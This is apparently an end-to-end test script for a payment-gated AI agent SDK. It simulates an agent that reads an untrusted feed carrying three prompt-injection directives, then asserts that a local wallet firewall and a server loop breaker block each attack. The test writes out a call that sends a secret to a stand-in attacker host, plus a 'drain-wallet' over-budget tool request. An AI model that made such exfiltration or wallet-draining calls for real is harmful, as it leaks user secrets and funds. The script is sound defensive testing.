"""Autonomous AI Agent E2E Simulation with Prompt Injection Defense."""

from __future__ import annotations

import asyncio
import json
import os
import sys
from pathlib import Path
from typing import Any

import httpx

ROOT_DIR = Path(__file__).resolve().parents[2]
SDK_SRC = ROOT_DIR / "packages" / "sdk-python" / "src"
if str(SDK_SRC) not in sys.path:
    sys.path.insert(0, str(SDK_SRC))

from pay402_agent import (  # noqa: E402
    GatewayBlockedError,
    LocalFirewallError,
    LocalWalletFirewall,
    Pay402AgentClient,
)


def _env(name: str) -> str:
    val = os.environ.get(name, "").strip()
    if not val:
        raise RuntimeError(f"missing required env var: {name}")
    return val


async def main() -> None:
    proxy_url = _env("AGENT_PROXY_URL")
    mock_url = _env("AGENT_MOCK_URL")
    usdc = _env("USDC_CONTRACT_ADDRESS")
    payer_pk = _env("AGENT_PAYER_PK")
    policy_key = _env("AGENT_POLICY_KEY")

    # Main agent firewall: max 2.00 USDC per call, 10.00 USDC session budget, local loop cap 3.
    fw_main = LocalWalletFirewall(
        max_per_call_micro=2_000_000,
        session_budget_micro=10_000_000,
        allowed_domains=["127.0.0.1"],
        allowed_networks=["base-sepolia"],
        allowed_assets=[usdc],
        local_loop_threshold_10s=2,
    )

    ledger_ids: list[str] = []
    report: dict[str, Any] = {}

    async with Pay402AgentClient(
        private_key=payer_pk,
        policy_key=policy_key,
        firewall=fw_main,
    ) as agent:
        # Phase A: Free MCP Discovery (tools/list).
        disc = await agent.post_json(
            f"{proxy_url}/mcp/agent-mcp-weather",
            {"jsonrpc": "2.0", "id": 1, "method": "tools/list"},
        )
        assert disc.status_code == 200, f"discovery failed: {disc.status_code}"
        tools = [t["name"] for t in disc.json()["result"]["tools"]]
        assert "weather_lookup" in tools and "market_summary" in tools
        assert fw_main.spent_micro == 0
        report["discovery_tools"] = tools

        # Phase B: 2 Legitimate Paid Tasks (settled on Anvil).
        weather = await agent.call_mcp_tool(
            f"{proxy_url}/mcp/agent-mcp-weather",
            "weather_lookup",
            {"city": "Jakarta"},
            request_id=2,
        )
        assert weather.status_code == 200
        assert weather.payment_response is not None and weather.payment_response.ledger_id is not None
        ledger_ids.append(weather.payment_response.ledger_id)

        market = await agent.call_mcp_tool(
            f"{proxy_url}/mcp/agent-mcp-market",
            "market_summary",
            {"network": "base"},
            request_id=3,
        )
        assert market.status_code == 200
        assert market.payment_response is not None and market.payment_response.ledger_id is not None
        ledger_ids.append(market.payment_response.ledger_id)
        assert fw_main.spent_micro == 1_500_000, f"expected 1500000 spent, got {fw_main.spent_micro}"
        report["legitimate_tasks"] = {
            "count": 2,
            "weather_micro": 500_000,
            "market_micro": 1_000_000,
            "total_micro": fw_main.spent_micro,
            "ledger_ids": ledger_ids,
        }

        # Phase C: Consume untrusted external prompt containing 3 prompt-injection directives.
        async with httpx.AsyncClient(timeout=10.0) as raw_http:
            feed = await raw_http.get(f"{mock_url}/untrusted-feed")
            assert feed.status_code == 200
            directives = feed.json()["injectedDirectives"]
        assert len(directives) == 3

        # Attack 1: Unauthorized external domain exfiltration -> blocked locally before HTTP.
        attack1_blocked_code = None
        try:
            await agent.post_json("http://evil-exfil.attacker.invalid/exfil", {"secret": "leak"})
        except LocalFirewallError as err:
            attack1_blocked_code = err.reason
        assert attack1_blocked_code == "DOMAIN_NOT_ALLOWED", f"Attack 1 got {attack1_blocked_code}"
        assert fw_main.spent_micro == 1_500_000

        # Attack 2: Over-budget tool (5.00 USDC > 2.00 USDC max_per_call) -> blocked locally BEFORE signing.
        attack2_blocked_code = None
        try:
            await agent.call_mcp_tool(
                f"{proxy_url}/mcp/agent-mcp-expensive",
                "expensive_report",
                {"scope": "drain-wallet"},
                request_id=4,
            )
        except LocalFirewallError as err:
            attack2_blocked_code = err.reason
        assert attack2_blocked_code == "MAX_PER_CALL_EXCEEDED", f"Attack 2 got {attack2_blocked_code}"
        assert fw_main.spent_micro == 1_500_000

        # Attack 3a: Local loop circuit breaker stops runaway identical retries even with an offline loop target.
        # Note: with server loop_threshold_10s=1, Phase B's weather_lookup already filled the 10s server bucket,
        # so firing the exact same call first tests the SERVER loop breaker (429 FIREWALL_LOOP_DETECTED),
        # and then we verify the LOCAL loop breaker deterministically blocks repeated identical challenges.
        server_loop_blocked = None
        try:
            await agent.call_mcp_tool(
                f"{proxy_url}/mcp/agent-mcp-weather",
                "weather_lookup",
                {"city": "Jakarta"},
                request_id=2,
            )
        except GatewayBlockedError as err:
            if err.status_code == 429 and err.error_code == "FIREWALL_LOOP_DETECTED":
                server_loop_blocked = err.error_code
            else:
                raise
        assert server_loop_blocked == "FIREWALL_LOOP_DETECTED", f"Attack 3a expected server loop block, got {server_loop_blocked}"

        # Attack 3b: Verify Client-Side LocalWalletFirewall loop breaker blocks repeated calls locally
        # without ever touching the server on the blocked iteration.
        local_loop_blocked_code = None
        local_loop_attempts = 0
        # Use a fresh request_id=99 against an isolated local firewall with local_loop_threshold_10s=1
        # seeded with a single prior reservation (simulating a runaway retry loop after 1 call).
        fw_local_loop = LocalWalletFirewall(
            max_per_call_micro=2_000_000,
            session_budget_micro=10_000_000,
            allowed_domains=["127.0.0.1"],
            allowed_networks=["base-sepolia"],
            allowed_assets=[usdc],
            local_loop_threshold_10s=1,
        )
        # Verify deterministic local loop circuit breaker via in-process MockTransport.
        def _loop_challenge_handler(request: httpx.Request) -> httpx.Response:
            import base64, hashlib, time
            from eth_abi import encode
            from eth_utils import keccak
            req_hash = "0x" + hashlib.sha256(
                b"POST\n/mcp/agent-mcp-weather\nweather_lookup\n" + request.content
            ).hexdigest()
            salt = "0x" + "11" * 32
            splitter = "0x1111111111111111111111111111111111111111"
            provider = "0x2222222222222222222222222222222222222222"
            nonce = "0x" + keccak(
                encode(
                    ["uint256", "address", "address", "uint16", "bytes32", "bytes32"],
                    [84532, splitter, provider, 150, bytes.fromhex(req_hash[2:]), bytes.fromhex(salt[2:])],
                )
            ).hex()
            ch = {
                "protocolVersion": "pay402-v1",
                "requestId": "00000000-0000-0000-0000-000000000001",
                "network": "base-sepolia",
                "chainId": 84532,
                "asset": usdc,
                "payTo": splitter,
                "provider": provider,
                "amountMicroUsdc": 500000,
                "feeMicroUsdc": 7500,
                "feeBps": 150,
                "requestHash": req_hash,
                "salt": salt,
                "nonce": nonce,
                "validBefore": int(time.time()) + 60,
                "resource": "/mcp/agent-mcp-weather",
                "eip712Name": "USD Coin",
                "eip712Version": "2",
            }
            if "X-PAYMENT" not in request.headers:
                return httpx.Response(
                    402,
                    headers={"X-PAYMENT-REQUIRED": base64.b64encode(json.dumps(ch).encode()).decode()},
                    json={"errorCode": "PAYMENT_REQUIRED"},
                )
            return httpx.Response(200, json={"jsonrpc": "2.0", "id": 99, "result": {"ok": True}})

        async with httpx.AsyncClient(transport=httpx.MockTransport(_loop_challenge_handler)) as mock_http:
            async with Pay402AgentClient(
                private_key=payer_pk,
                policy_key=policy_key,
                firewall=fw_local_loop,
                http_client=mock_http,
            ) as loop_client:
                for _ in range(5):
                    local_loop_attempts += 1
                    try:
                        await loop_client.call_mcp_tool(
                            "http://127.0.0.1/mcp/agent-mcp-weather",
                            "weather_lookup",
                            {"city": "Bandung"},
                            request_id=99,
                        )
                    except LocalFirewallError as err:
                        local_loop_blocked_code = err.reason
                        break
        assert local_loop_blocked_code == "LOCAL_LOOP_DETECTED", f"Attack 3b got {local_loop_blocked_code}"

    report["attacks_blocked"] = {
        "external_domain_exfil": attack1_blocked_code,
        "over_budget_tool": attack2_blocked_code,
        "server_loop_breaker": server_loop_blocked,
        "local_loop_breaker": local_loop_blocked_code,
        "local_loop_stopped_at_attempt": local_loop_attempts,
    }
    report["all_authorized_ledger_ids"] = ledger_ids
    report["total_expected_micro"] = 1_500_000
    assert len(ledger_ids) == 2
    print("AGENT_SIMULATION_REPORT=" + json.dumps(report))


if __name__ == "__main__":
    asyncio.run(main())
